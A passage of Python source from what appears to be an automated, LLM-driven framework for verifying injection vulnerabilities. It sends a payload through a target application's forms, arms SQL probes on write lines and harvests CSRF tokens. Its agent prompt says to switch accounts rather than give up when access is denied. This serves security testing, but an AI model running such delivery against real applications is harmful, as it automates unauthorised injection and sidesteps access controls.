            content_type=str(response.get("content_type") or ""),
            html=str(response.get("body") or ""),
            probe_hit=bool(evidence.get("executed")),
            plan_source="template",
            account=account,
        )
        template_delivery = Delivery(plan=plan, attempts=[attempt], tag=attempt_tag)
        submitted_info: dict[str, Any] = {
            "method": method,
            "url": url,
            "values": {**tagged_query, **tagged_body},
            "account": account,
        }
        if evidence.get("executed"):
            stage("I5", True, f"sent the request I2 named; the write point ran ({field})")
            notes["payload"] = marked
            return template_delivery, submitted_info, marked, ""
        rebuilt = await _retry_with_a_new_value(
            kernel=kernel,
            case_id=case_id,
            template_raw=template_raw,
            template=request_template,
            payload=payload,
            evidence=evidence,
            submitted=submitted_info,
            target={"file": sink_file, "line": sink_line},
            sink_file=sink_file,
            sink_line=sink_line,
            text=text,
            notes=notes,
            stages=stages,
        )
        if rebuilt[0] is not None:
            return rebuilt[0], rebuilt[1], rebuilt[2], ""
        stage("I5", False, "the request I2 named did not reach the write point")
        await _canary_request(
            kernel=kernel,
            case_id=case_id,
            template=template_raw,
            target={"file": sink_file, "line": sink_line},
            notes=notes,
            mode="reject",
        )
        notes["write_failure_evidence"] = {
            "method": method,
            "url": url,
            "values": {**tagged_query, **tagged_body},
            "error": evidence.get("error") or "the write point did not run",
            "feedback": evidence.get("feedback") or "",
        }
        return None, submitted_info, marked, "WRITE_NOT_REACHED"

    model = LlmClient.from_env()
    if model is None:
        stage("I5", False, "no model configured for I5")
        return None, {}, payload, "ENV_ERROR"

    # ---- I4/I5 delivery: use the application's own form ----
    # The model plans the request; local code only fills a page every field
    # blank and validates the plan. Execution (probe/verify) decides if it worked.
    fallback = {
        name: _default_field_value(name, form.types.get(name, "text"), value)
        for name, value in form.fields.items()
    }
    fallback[field_name] = payload
    # A hidden token from the entry GET can be stale by the time the write is
    # sent; take one fresh page and copy whatever token that page carries.
    # Everything else is shipped as the model planned it: field formats in the
    # browser are not a server-side rule.
    refreshed = await _refresh_tokens(
        call,
        page_url=str(notes.get("entry_url") or base_url),
        action=form.action,
        values=fallback,
    )
    if refreshed:
        notes["tokens_refreshed"] = sorted(refreshed)
    def _diagnose(html: str, status: Any, probe_hit: bool) -> str:
        parts = [f"HTTP {status}"]
        if not probe_hit:
            parts.append(
                "no SQL matched the armed target lines, so the request did not reach the sink"
            )
        if html:
            lowered = html.lower()
            for keyword in (
                "error",
                "fatal",
                "warning",
                "invalid",
                "required",
                "not found",
                "can not use both",
            ):
                position = lowered.find(keyword)
                if position >= 0:
                    snippet = " ".join(html[max(0, position - 60): position + 140].split())
                    parts.append(f"page text near {keyword!r}: {snippet}")
                    break
            if tag not in html:
                parts.append("the case tag does not appear in the response")
        return "; ".join(parts)

    submitted: dict[str, Any] = {}
    sent_values: dict[str, str] = {}
    armed = False
    arm_targets: list[dict[str, Any]] = []
    # A single request can insert into several tables (a parent row plus the row
    # that stores the payload), so arm every INSERT in the window, not just the
    # first one, plus the read site when it lives in another file.
    window = [item for item in source.get("lines") or [] if isinstance(item, dict)]
    for number in _insert_lines(window):
        arm_targets.append({"file": sink_file, "line": number})
    if read_file and read_line and (read_file, read_line) not in {
        (sink_file, number) for number in _insert_lines(window)
    }:
        arm_targets.append({"file": read_file, "line": read_line})
    async def _send(
        method: str,
        values: dict[str, str],
        files: dict[str, dict[str, str]],
        account: str = "",
        url: str = "",
        headers: dict[str, str] | None = None,
        query: dict[str, str] | None = None,
    ) -> dict[str, Any]:
        sent_values.clear()
        sent_values.update(values)
        target = url or form.action
        extra = dict(headers or {})
        get = method.upper() == "GET"
        params = {str(key): str(value) for key, value in (query or {}).items()}
        if get:
            params.update({str(key): str(value) for key, value in values.items()})
            body = ""
        else:
            body = urlencode(values)
            extra.setdefault("Content-Type", "application/x-www-form-urlencoded")
        if armed:
            page = await call(
                "probe_run",
                {
                    "case_id": case_id,
                    "url": target,
                    "method": method,
                    "params": params,
                    **({"body": body, "files": files} if not get else {"files": {}}),
                    "headers": extra,
                    "capture_html": True,
                    "account_label": account,
                    "allow_miss": True,
                },
            )
            http = page.get("http") or {}
            queries = page.get("queries") or []
            hit = any(int(query.get("affected_rows") or 0) > 0 for query in queries)
            return {
                "status": http.get("status"),
                "body": str(http.get("html") or ""),
                "content_type": str(http.get("content_type") or "text/html"),
                "probe_hit": hit,
                "raw": page,
            }
        page = await call(
            "http_request",
            {
                "method": method,
                "url": target,
                "params": params,
                **({"body": body, "files": files} if not get else {}),
                "headers": extra,
                "account_label": account,
            },
        )
        return {
            "status": page.get("status"),
            "body": str(page.get("body") or ""),
            "content_type": str(page.get("content_type") or "text/html"),
            "probe_hit": False,
            "raw": page,
        }

    async def _accept(attempt: DeliveryAttempt, page: dict[str, Any]) -> bool:
        attempt.extra["raw"] = page.get("raw") or {}
        status = int(attempt.status or 0)
        return status < 400 and (not armed or attempt.probe_hit)

    if arm_targets:
        try:
            await call(
                "probe_arm",
                {
                    "case_id": case_id,
                    "targets": arm_targets,
                    "output": f"inject-{tag}.json",
                },
            )
            armed = True
        except ToolCallError as exc:
            notes["probe_error"] = str(exc.envelope.error.message if exc.envelope.error else exc)
    copy_delivery: dict[str, Any] | None = None
    if copy_only and copy_paths:
        chain_path = next((path for path in copy_paths if path.get("hops")), None)
        if chain_path is not None:
            from tia.dom.copy_run import run_copy_chain

            notes["copy_path_id"] = str(chain_path.get("path_id") or "")
            chain = await run_copy_chain(
                call,
                case_id=case_id,
                copy_path=chain_path,
                base_url=base_url,
                payload=payload,
                tag=tag,
            )
            notes["copy_hops"] = chain["hops"]
            if chain["ok"]:
                copy_delivery = {
                    "accepted": True,
                    "probed": True,
                    "stored": int(chain["stored"] or 0),
                    "submitted": dict(chain["submitted"] or {}),
                }
                notes["write_signal"] = "copy_path"
                target["columns"] = list(
                    dict.fromkeys(
                        [
                            *[str(column) for column in target.get("columns") or []],
                            *[
                                str(hop.get("column") or "")
                                for hop in chain_path.get("hops") or []
                                if hop.get("column")
                            ],
                        ]
                    )
                )
            else:
                notes["copy_failure"] = chain["failed_kind"]
    chain_delivery: dict[str, Any] | None = None
    if chain_only and chain_steps:
        from tia.dom.chain_run import run_chain

        walked = await run_chain(
            call,
            case_id=case_id,
            chain=chain_steps,
            base_url=base_url,
            payload=payload,
            tag=tag,
        )
        notes["chain_hops"] = walked["hops"]
        if walked["ok"]:
            chain_delivery = {
                "accepted": True,
                "probed": True,
                "stored": int(walked["stored"] or 0),
                "submitted": dict(walked["submitted"] or {}),
            }
            notes["write_signal"] = "chain"
            _merge_chain_columns(target, chain_steps)
        else:
            notes["chain_failure"] = walked["failed_kind"]
    entry_method = "GET" if notes.get("entry_method") == "GET" else "POST"
    skip_delivery = (copy_only and copy_paths) or (chain_only and chain_steps)
    delivery: Delivery | None = None
    if not skip_delivery:
        attempts: list[DeliveryAttempt] = []
        last_page: dict[str, Any] = {}
        catalog_accounts = public_catalog(get_runtime().settings.accounts_path)

        def _fingerprint(
            method: str,
            url: str,
            query: dict[str, str],
            params: dict[str, str],
            account: str,
        ) -> tuple[Any, ...]:
            return (
                method.upper(),
                url,
                tuple(sorted(query.items())),
                tuple(sorted(params.items())),
                account,
            )

        def _parse_request(
            reply: dict[str, Any],
        ) -> tuple[str, str, dict[str, str], dict[str, str], str] | None:
            method = str(reply.get("method") or entry_method).upper()
            url = str(reply.get("url") or form.action)
            query_raw = reply.get("query")
            params_raw = reply.get("params")
            if params_raw is None:
                params_raw = reply.get("values")
            if query_raw is not None and not isinstance(query_raw, dict):
                return None
            if params_raw is not None and not isinstance(params_raw, dict):
                return None
            query = {
                str(key): str(value)
                for key, value in (query_raw or {}).items()
                if value is not None
            }
            params = {
                str(key): str(value)
                for key, value in (params_raw or {}).items()
                if value is not None
            }
            account = str(reply.get("account") or "")
            return method, url, query, params, account

        async def _send_tool(arguments: dict[str, Any]) -> dict[str, Any]:
            parsed = _parse_request(arguments)
            if parsed is None:
                return {
                    "accepted": False,
                    "error": "query and params must be objects of name: value",
                }
            method, url, query, params, account = parsed
            # A browser sends every form field, including hidden tokens; seed
            # the ones that already carry a value so a CSRF token reaches the
            # page without the model having to remember it.
            for name, default in form.fields.items():
                if default and name != field_name:
                    params.setdefault(str(name), str(default))
            # I4 chose the field, I3 wrote the value: the payload is the
            # framework's material, so it is always placed here, not typed by
            # the model.
            params = dict(params)
            params[field_name] = payload
            if len(attempts) >= WRITE_ATTEMPTS:
                return {
                    "accepted": False,
                    "error": f"the write attempt budget ({WRITE_ATTEMPTS} sends) is spent",
                }
            # Roll the tag for this one request; the value that reaches the
            # application carries it, and I6 looks for this same tag.
            attempt_tag = roll_tag()
            tagged = {
                str(key): attach_tag(str(value), attempt_tag)
                for key, value in params.items()
            }
            tagged[field_name] = attach_tag(str(payload), attempt_tag)
            tagged_query = {
                str(key): attach_tag(str(value), attempt_tag)
                for key, value in query.items()
            }
            notes.setdefault("attempt_tags", []).append(attempt_tag)
            page = await _send(method, tagged, {}, account, url, query=tagged_query)
            attempt = DeliveryAttempt(
                round=len(attempts),
                method=method,
                url=url,
                values=tagged,
                payload=attach_tag(payload, attempt_tag),
                plan_source="investigation",
                account=account,
                tag=attempt_tag,
                status=page.get("status"),
                content_type=str(page.get("content_type") or "text/html"),
                html=str(page.get("body") or ""),
                probe_hit=bool(page.get("probe_hit")),
            )
            attempt.extra["raw"] = page.get("raw") or {}
            attempt.extra["query"] = tagged_query
            attempts.append(attempt)
            last_page.clear()
            last_page.update(
                {"status": attempt.status, "probe_hit": attempt.probe_hit}
            )
            ok = int(attempt.status or 0) < 400 and (not armed or attempt.probe_hit)
            notes.setdefault("write_sends", []).append({"tag": attempt_tag, "ok": ok, "probe_hit": attempt.probe_hit})
            raw = page.get("raw") or {}
            queries = [item for item in raw.get("queries") or [] if isinstance(item, dict)]
            write_sql = [
                str(item.get("sql") or "")
                for item in queries
                if str(item.get("operation") or "").lower()
                in {"insert", "update", "delete"}
                or item.get("write")
            ]
            body = str(page.get("body") or "")
            return {
                "accepted": ok,
                "status": attempt.status,
                "redirect_to": str((raw.get("http") or {}).get("location") or ""),
                "probe_hit": attempt.probe_hit,
                "write_sql": write_sql,
                "tag_in_db": bool(attempt.probe_hit),
                "body": body[:600],
                "accounts": [
                    f"{item['label']}({','.join(item.get('roles') or [])})"
                    for item in catalog_accounts
                ],
            }

        submitted_plan: list[
            tuple[str, str, dict[str, str], dict[str, str], str]
        ] = []

        async def _investigate_call(
            tool: str, arguments: dict[str, Any], **kwargs: Any
        ) -> dict[str, Any]:
            if tool == "send_write_request":
                return await _send_tool(arguments)
            return await call(tool, arguments, **kwargs)

        def _accept_submit(reply: dict[str, Any]) -> tuple[bool, str]:
            parsed = _parse_request(reply)
            if parsed is None:
                return False, "query and params must be objects of name: value"
            method, url, query, params, account = parsed
            submitted_plan.append((method, url, query, params, account))
            return True, ""

        i5_context = [
            f"write handler: {form.action} ({entry_method})",
            f"payload goes through field: {field_name}",
            f"payload to send (the framework appends its tag): {payload}",
            f"page the form came from: {str(notes.get('entry_url') or base_url)}",
            "candidate fields: " + ", ".join(sorted(form.fields)),
            "page fields and their empty values: "
            + json.dumps(
                {
                    name: _default_field_value(
                        name, form.types.get(name, "text"), value
                    )
                    for name, value in form.fields.items()
                },
                ensure_ascii=False,
            ),
        ]
        if feedback:
            i5_context.append("previous attempt failed:" + chr(10) + feedback)
        await run_investigation(
            model,
            _investigate_call,
            agent="inject",
            stage="I5 deliver",
            task=(
                "Send the payload through the application's own write path. Use "
                "send_write_request with the method, the base url, the query "
                "parameters that select the action, the form fields as params, "
                "and the account a browser would use; read the observation it "
                "returns (status, redirect, whether the write statement ran, "
                "whether the tag is in the database) and adjust the request a "
                "few times if needed. Dispatch parameters such as action, page "
                "or id usually belong in query; form fields belong in params. "
                "Submit only once a request has actually reached the write "
                "point. If the page bounces you to a login page with no "
                "permission, switch the account instead of giving up."
            ),
            context=chr(10).join(i5_context),
            tools=[
                "send_write_request",
                "source_read",
                "source_grep",
                "form_parse",
                "db_read",
                "http_request",
                "trace_run",
            ],
            submit_schema=(
                '{"method": "GET|POST", "url": "<write handler>", '
                '"query": {"<name>": "<value>"}, '
                '"params": {"<name>": "<value>"}, "account": "<label or empty>", '
                '"why": "<which observation proved it arrived>"}'
            ),
            validate=_accept_submit,
            notes=notes,
            prior=prior_facts(notes),
        )
        if submitted_plan:
            method, url, query, params, account = submitted_plan[-1]
            params = dict(params)
            params[field_name] = payload
            submitted_tag = roll_tag()
            submitted_values = {
                str(key): attach_tag(str(value), submitted_tag)
                for key, value in params.items()
            }
            submitted_values[field_name] = attach_tag(str(payload), submitted_tag)
            submitted_query = {
                str(key): attach_tag(str(value), submitted_tag)
                for key, value in query.items()
            }
            notes.setdefault("attempt_tags", []).append(submitted_tag)
            page = await _send(method, submitted_values, {}, account, url, query=submitted_query)
            attempt = DeliveryAttempt(
                round=len(attempts),
                method=method,
                url=url,
                values=submitted_values,
                payload=attach_tag(payload, submitted_tag),
                plan_source="submit",
                account=account,
                tag=submitted_tag,
                status=page.get("status"),
                content_type=str(page.get("content_type") or "text/html"),
                html=str(page.get("body") or ""),
                probe_hit=bool(page.get("probe_hit")),
            )
            attempt.extra["raw"] = page.get("raw") or {}
            attempt.extra["query"] = submitted_query
            attempts.append(attempt)
            params = submitted_values
            full_url = url
            if query:
                joiner = "&" if "?" in url else "?"
                full_url = f"{url}{joiner}{urlencode(query)}"
            planned = PlannedRequest(
                url=full_url,
                method=method,
                values=params,
                payload_field=field_name,
                payload=payload,
                source="investigation",
                account=account,
                reason=str(notes.get("investigations") or ""),
            )
            delivery = Delivery(plan=planned, attempts=attempts, tag=tag)
            sent_values.clear()
            sent_values.update(params)
            submitted = dict((attempts[-1].extra.get("raw") or {}) if attempts else {})
        elif attempts:
            notes["write_failure_evidence"] = {
                "attempts": [item.to_dict() for item in attempts],
                "last_status": attempts[-1].status,
            }
            notes["stage_trace"] = list(notes.get("stage_trace") or []) + [
                {
                    "stage": "I5",
                    "note": f"{len(attempts)} sends, write point never reached",
                    "verdict": "WRITE_NOT_REACHED",
                }
            ]
    if delivery is not None:
        notes["write_attempts"] = [item.to_dict() for item in delivery.attempts]
    if delivery is not None and delivery.plan is not None:
        notes["request_plan"] = delivery.plan.to_dict()
        if delivery.plan.warnings:
            notes["request_plan_warnings"] = delivery.plan.warnings
        if delivery.plan.payload:
            payload = delivery.plan.payload
            notes["payload"] = payload
        if delivery.plan.column and delivery.plan.column in widths:
            width = widths.get(delivery.plan.column)
            if width is None or len(payload) <= int(width):
                chosen_column = delivery.plan.column
                target["column"] = chosen_column
                notes["column_chosen_by"] = "llm"
            else:
                notes["column_rejected"] = (
                    f"{delivery.plan.column} holds {width} chars, payload needs {len(payload)}"
                )
        notes["entry"] = {
            "url": delivery.plan.url or form.action,
            "method": delivery.plan.method.lower(),
            "field": delivery.plan.payload_field or field_name,
            "fields": dict(form.fields),
            "planned_by": delivery.plan.source,
        }
    walked_delivery = copy_delivery or chain_delivery
    if walked_delivery is not None:
        probed = True
        stored = int(walked_delivery["stored"] or 0)
        submitted = dict(walked_delivery["submitted"] or {})
        accepted = True
    else:
        probed = armed and delivery is not None and delivery.last is not None and bool(
            delivery.last.probe_hit
        )
        stored = 0
        if (
            delivery is not None
            and delivery.last is not None
            and int(delivery.last.status or 0) < 400
            and not probed
        ):
            # The application may write a different statement than the modelled
            # one (or a new row); look for the tag in the stored data instead.
            try:
                stored = await _count_tagged_rows(kernel, str(target["table"]), tag)
            except ToolCallError:
                stored = 0
        accepted = (
            delivery is not None
            and delivery.last is not None
            and int(delivery.last.status or 0) < 400
            and (not armed or probed or stored > 0)
        )
    notes["write_signal"] = (
        "probe" if probed else ("db_read" if stored > 0 else ("status" if not armed else "none"))
    )
    if copy_delivery is not None:
        notes["write_signal"] = "copy_path"
    elif chain_delivery is not None:
        notes["write_signal"] = "chain"
    if copy_delivery is None and delivery is not None:
        submitted = dict((delivery.last.extra.get("raw") if delivery.last else {}) or {})
    if not accepted and sent_values and target.get("table"):
        # The application's INSERT may need rows it never created (a parent key,
        # a non-null scope column).  Resolve them once and send the same request.
        plan = await _probe_state(kernel, case_id, target, notes)
        if plan is not None:
            try:
                retry = await _send(
                    delivery.plan.method if delivery is not None and delivery.plan else "POST",
                    dict(sent_values),
                    {},
                    delivery.plan.account if delivery is not None and delivery.plan else "",
                )
            except ToolCallError as exc:
                notes["state_probe_retry_error"] = f"{exc.code.value}: {exc.message}"
            else:
                retry_status = int(retry.get("status") or 0)
                retry_probed = bool(retry.get("probe_hit"))
                retry_stored = 0
                if retry_status < 400 and not retry_probed:
                    with contextlib.suppress(ToolCallError):
                        retry_stored = await _count_tagged_rows(
                            kernel, str(target["table"]), tag
                        )
                notes["state_probe_retry"] = {
                    "status": retry_status,
                    "probed": retry_probed,
                    "stored": retry_stored,
                }
                if retry_status < 400 and (retry_probed or retry_stored > 0):
                    accepted = True
                    stored = retry_stored or 1
                    notes["write_signal"] = "probe" if retry_probed else "db_read"
    if delivery is not None and delivery.last is not None and not submitted:
        submitted = {"http": {"status": delivery.last.status, "html": delivery.last.html}}
    if not accepted and copy_paths and not copy_only:
        # A direct write cannot carry the marker; walk the copy chain instead:
        # the entry hop stores the payload, later hops make the application
        # copy it into the column the read path renders.
        from tia.dom.copy_run import run_copy_chain

        chain_path = next((path for path in copy_paths if path.get("hops")), None)
        if chain_path is not None:
            notes["copy_path_id"] = str(chain_path.get("path_id") or "")
            chain = await run_copy_chain(
                call,
                case_id=case_id,
                copy_path=chain_path,
                base_url=base_url,
                payload=payload,
                tag=tag,
            )
            notes["copy_hops"] = chain["hops"]
            if chain["ok"]:
                accepted = True
                probed = True
                stored = int(chain["stored"] or 0)
                submitted = dict(chain["submitted"] or {})
                notes["write_signal"] = "copy_path"
                target["columns"] = list(
                    dict.fromkeys(
                        [
                            *[str(column) for column in target.get("columns") or []],
                            *[
                                str(hop.get("column") or "")
                                for hop in chain_path.get("hops") or []
                                if hop.get("column")
                            ],
                        ]
                    )
                )
            else:
                notes["copy_failure"] = chain["failed_kind"]
    if not accepted and chain_steps and not chain_only:
        from tia.dom.chain_run import run_chain

        walked = await run_chain(
            call,
            case_id=case_id,
            chain=chain_steps,
            base_url=base_url,
            payload=payload,
            tag=tag,
        )
        notes["chain_hops"] = walked["hops"]
        if walked["ok"]:
            accepted = True
            probed = True
            stored = int(walked["stored"] or 0)
            submitted = dict(walked["submitted"] or {})
            notes["write_signal"] = "chain"
            _merge_chain_columns(target, chain_steps)
        else:
            notes["chain_failure"] = walked["failed_kind"]
    if not accepted:
        if armed:
            with contextlib.suppress(ToolCallError):
                await call("probe_disarm", {"case_id": case_id})
        stage("I5", False, "POST never reached the sink")
        return None, {}, payload, "WRITE_NOT_REACHED"
    if armed:
        with contextlib.suppress(ToolCallError):
            await call("probe_disarm", {"case_id": case_id})
    state["pending"] = True
    state["column"] = str(target.get("column") or chosen_column)
    state["columns"] = [str(c) for c in target.get("columns") or [] if str(c)]
    extra_tables: list[str] = []
    extra_rows: list[dict[str, Any]] = []
    for query in submitted.get("queries") or []:
        write = query.get("write") or {}
        table = str(write.get("table") or "")
        if not table or table == str(target["table"]):
            continue
        if table not in extra_tables:
            extra_tables.append(table)
        insert_id = query.get("last_insert_id")
        if insert_id:
            extra_rows.append({"table": table, "id": insert_id})
    state["extra_tables"] = extra_tables
    state["extra_rows"] = extra_rows
    status = submitted.get("http", {}).get("status") if armed else submitted.get("status")
    stage("I5", True, f"POST {form.action} → {status} probe={armed}")
    if armed and (submitted.get("queries") or []):
        query = (submitted.get("queries") or [{}])[0]
        notes["probe"] = {
            "mode": submitted.get("mode"),
            "targets": submitted.get("targets"),
            "by_target": submitted.get("by_target"),
            "sql": query.get("sql"),
            "statements": [
                str(item.get("sql") or "")
                for item in (submitted.get("queries") or [])
                if item.get("sql")
            ],
            "bindings": query.get("bindings"),
            "affected_rows": query.get("affected_rows"),
            "last_insert_id": query.get("last_insert_id"),
            "matched_at": query.get("matched_at"),
        }
    if int(status or 0) >= 400:
        return None, {}, payload, "WRITE_NOT_REACHED"


    return delivery, submitted, payload, ""


async def _refresh_tokens(
    call: Any,
    *,
    page_url: str,
    action: str,
    values: dict[str, str],
) -> list[str]:
    """Copy the CSRF token from a fresh page into the request, if one exists."""
    if not page_url:
        return []
    try:
        page = await call("http_request", {"method": "GET", "url": page_url})
    except ToolCallError:
        return []
    if int(page.get("status") or 0) >= 400:
        return []
    html_text = str(page.get("body") or "")
    forms = forms_from_document(parse(html_text), page_url)
    if not forms:
        return []
    match = next((item for item in forms if item.action == action), None) or forms[0]
    names: list[str] = []
    for item in match.fields:
        wanted = item.name in values or re.search(
            r"token|csrf|nonce|security|authenticity", item.name, re.I
        )
        if item.type == "hidden" and wanted and item.value:
            values[item.name] = item.value
            names.append(item.name)
    return names


def _params_from_constraint(item: dict[str, str]) -> dict[str, str]:
    """Pull name=value pairs out of a request constraint's action text."""
    text = " ".join([item.get("action") or "", item.get("constraint") or "", item.get("wanted") or ""])
    pairs: dict[str, str] = {}
    for name, value in re.findall(r"([A-Za-z_][A-Za-z0-9_]*)=([^\s&,;]+)", text):
        if name.lower() in {"http", "https"}:
            continue
        if value.startswith("//"):
            continue
        pairs[name] = value
    return pairs


async def _stage_i0_6_write_point(
    *,
    kernel: Kernel,
    constraint: dict[str, Any],
    read_point: dict[str, Any] | None,
    accounts: list[dict[str, Any]],
    notes: dict[str, Any],
) -> dict[str, Any] | None:
    """Locate the code that writes ``table.column`` for an extra SQL condition.

    Anchored on the condition's read point: the model looks for the assignment
    or statement that writes this column, never for a role or a screen name.
    """

    model = LlmClient.from_env()
    if model is None:
        return None

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    table = str(constraint.get("table") or "")
    column = str(constraint.get("column") or "")
    window = ""
    if isinstance(read_point, dict) and read_point.get("file"):
        with contextlib.suppress(ToolCallError):
            source = await call(
                "source_read",
                {
                    "file": str(read_point.get("file")),
                    "around": {"line": int(read_point.get("line") or 1), "n": 80},
                },
            )
            window = "\n".join(
                f"{item.get('n')}: {item.get('text')}" for item in source.get("lines") or []
            )

    accepted: list[dict[str, Any]] = []

    def _accept(reply: dict[str, Any]) -> tuple[bool, str]:
        file = str(reply.get("file") or "").strip()
        try:
            line = int(reply.get("line") or 0)
        except (TypeError, ValueError):
            line = 0
        if not file or line <= 0:
            return False, "file and a positive line are required"
        if not str(reply.get("code") or "").strip():
            return False, "code is required: the line that writes this column"
        accepted.append(
            {
                "file": file,
                "line": line,
                "code": str(reply.get("code"))[:400],
                "evidence": str(reply.get("evidence") or "")[:400],
            }
        )
        return True, ""

    context = "\n".join(
        [
            f"condition: {table}.{column} = {constraint.get('value')!r}",
            f"predicate: {constraint.get('predicate') or '(none)'}",
            f"read point: {json.dumps(read_point or {}, ensure_ascii=False)}",
            window and f"source around the read point:\n{window}" or "",
        ]
    )
    found = await run_investigation(
        model,
        call,
        agent="inject",
        stage=f"I0.6 write point {table}.{column}",
        task=(
            f"Find the code that writes {table}.{column}. Look for the assignment "
            "or statement that sets this column on this table, and report the exact "
            "file, line and code. Do not guess from a screen name or a role."
        ),
        context=context,
        tools=["source_grep", "source_read", "includer_trace", "form_parse"],
        submit_schema=(
            '{"file":"relative path","line":123,"code":"the line that writes the column",'
            '"evidence":"how you found it"}'
        ),
        validate=_accept,
        notes=notes,
        prior=prior_facts(notes, db=True),
    )
    return accepted[-1] if found is not None and accepted else None


async def _probe_read_point(
    kernel: Kernel,
    *,
    case_id: str,
    url: str,
    read_point: str,
    account: str = "",
) -> dict[str, Any]:
    """Arm the read point once, run the read request, keep the raw SQL and rows.

    Supplementary evidence only: failures are recorded and never change a verdict.
    """
    file, _, line_text = str(read_point).partition(":")
    try:
        line = int(line_text)
    except ValueError:
        return {"error": f"read point {read_point!r} is not file:line"}
    try:
        await kernel.call(
            "probe_arm", {"case_id": case_id, "file": file, "line": line}
        )
        page = await kernel.call(
            "probe_run",
            {"case_id": case_id, "url": url, **({"account_label": account} if account else {})},
        )
        page = page if isinstance(page, dict) else {}
        await kernel.call("probe_disarm", {})
    except ToolCallError as exc:
        with contextlib.suppress(ToolCallError):
            await kernel.call("probe_disarm", {})
        return {"error": str(exc)}
    queries = page.get("queries") or []
    rows: list[dict[str, Any]] = []
    for query in queries:
        for row in query.get("rows") or []:
            if isinstance(row, dict):
                rows.append(row)
    return {
        "read_point": read_point,
        "url": url,
        "queries": [
            {"sql": str(query.get("sql") or ""), "rows": query.get("rows") or []}
            for query in queries
        ],
        "rows": rows,
    }


def _login_wall(response: dict[str, Any]) -> bool:
    final = str(response.get("final_url") or "")
    if "login" in final.lower():
        return True
    chain = response.get("redirect_chain") or []
    location = ""
    if chain and isinstance(chain[-1], dict):
        location = str(chain[-1].get("location") or "")
    return looks_like_login(
        int(response.get("status") or 0), location, str(response.get("body") or "")
    )


async def _run_constraint_action(
    kernel: Kernel,
    *,
    case_id: str,
    point: dict[str, Any],
    request: dict[str, Any],
    notes: dict[str, Any],
) -> dict[str, Any]:
    """Send one constraint action with the write point armed, then read what ran.

    The probe turns "the page answered 200" into "this statement executed or
    not", which is what the next I3 round needs to see.
    """
    output = f"constraint-{case_id[-8:]}.json"
    armed = False
    try:
        await kernel.call(
            "probe_arm",
            {
                "case_id": case_id,
                "targets": [{"file": point["file"], "line": int(point.get("line") or 0)}],
                "output": output,
            },
        )
        armed = True
        arguments: dict[str, Any] = {
            "case_id": case_id,
            "url": request["url"],
            "method": str(request.get("method") or "GET"),
            "params": dict(request.get("params") or {}),
            "capture_html": True,
            "account_label": str(request.get("account_label") or ""),
            "allow_miss": True,
        }
        if request.get("body"):
            arguments["body"] = request["body"]
            arguments["headers"] = dict(request.get("headers") or {})
        response = await kernel.call("probe_run", arguments)
    except (ToolCallError, ToolError) as exc:
        return {
            "response": {},
            "queries": [],
            "executed": False,
            "error": f"action request failed: {exc}",
            "feedback": f"the request failed: {exc}",
        }
    finally:
        if armed:
            with contextlib.suppress(ToolCallError, ToolError):
                await kernel.call("probe_disarm", {"case_id": case_id})
    response = response if isinstance(response, dict) else {}
    queries = [item for item in response.get("queries") or [] if isinstance(item, dict)]
    return {"response": response, "queries": queries, "executed": bool(queries), "error": ""}


_TOKEN_NAMES = ("formid", "csrf", "token", "nonce", "security", "authenticity")


def _is_token(name: str) -> bool:
    low = name.lower()
    return any(key in low for key in _TOKEN_NAMES)


async def _action_tokens(
    kernel: Kernel, *, url: str, account: str, params: dict[str, Any] | None = None
) -> dict[str, str]:
    """Read the entry page and copy the CSRF-ish values it publishes.

    The page itself knows the token (a hidden input or a link), so the action
    request is assembled from what the application said, not from a guess.  A
    failed read just means no token: the planned request still goes out.
    """
    arguments: dict[str, Any] = {"url": url, "method": "GET"}
    if params:
        arguments["params"] = dict(params)
    if account:
        arguments["account_label"] = account
    try:
        page = await kernel.call("http_request", arguments)
    except (ToolCallError, ToolError):
        return {}
    if int((page or {}).get("status") or 0) >= 400:
        return {}
    body = str((page or {}).get("body") or "")
    found: dict[str, str] = {}
    for tag in re.findall(r"<input\b[^>]*>", body, re.I):
        name_match = re.search(r'name="([^"]+)"', tag, re.I)
        value_match = re.search(r'value="([^"]*)"', tag, re.I)
        if name_match is None or value_match is None:
            continue
        name = unescape(name_match.group(1))
        if _is_token(name):
            found.setdefault(name, unescape(value_match.group(1)))
    for href in re.findall(r'href="([^"]+)"', body, re.I):
        query = parse_qs(urlsplit(unescape(href)).query)
        for name, values in query.items():
            if values and _is_token(name):
                found.setdefault(name, values[0])
    return found


CONSTRAINT_RETRY_NOTICE = (
    "Before you answer, check whether your previous submission was wrong. "
    "If it was wrong, fix it; if it was right, submit exactly the same request "
    "again. Reply only with the submit action; an empty answer or anything "
    "other than the required format is not accepted."
)


def _constraint_brief(constraint: dict[str, Any]) -> str:
    """The whole constraint I0.5 stated, in its own words, for I2 to read."""
    parts = [
        str(constraint.get("requirement") or constraint.get("constraint") or "")
    ]
    for key in ("table", "column", "wanted", "why", "action", "evidence"):
        value = constraint.get(key)
        if value:
            parts.append(f"{key}: {value}")
    return chr(10).join(part for part in parts if part)


async def _apply_constraint_via_entry(
    *,
    kernel: Kernel,
    case_id: str,
    base_url: str,
    constraint: dict[str, Any],
    read_point: dict[str, Any] | None,
    target: dict[str, Any],
    tag: str,
    notes: dict[str, Any],
    stages: list[StageRecord],
    accounts: list[dict[str, Any]],
    write_slice: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """I1 -> I2 -> send -> I6: satisfy one condition through the app own entry."""

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    table = str(constraint.get("table") or "")
    column = str(constraint.get("column") or "")
    value = str(constraint.get("value") or "")
    info: dict[str, Any] = {
        "constraint_id": constraint.get("constraint_id"),
        "table": table,
        "column": column,
        "value": value,
    }
    point: dict[str, Any]
    if write_slice is not None:
        point = {
            "file": str(write_slice.get("sinkFile") or ""),
            "line": int(write_slice.get("sinkLine") or 0),
        }
        info["write_slice_id"] = str(write_slice.get("slice_id") or "")
        stage("I1", True, f"pairing gave {point['file']}:{point['line']} for {table}.{column}")
        synthetic = dict(write_slice)
        synthetic.setdefault("origin", "constraint")
    else:
        found_point = await _stage_i0_6_write_point(
            kernel=kernel,
            constraint=constraint,
            read_point=read_point,
            accounts=accounts,
            notes=notes,
        )
        if found_point is None:
            stage("I0.6", False, f"CONSTRAINT_UNSATISFIED no write point for {table}.{column}")
            info["error"] = "no write point was located"
            return {"ok": False, "info": info}
        point = found_point
        stage("I0.6", True, f"{point['file']}:{point['line']} writes {table}.{column}")
        synthetic = {
            "sinkFile": point["file"],
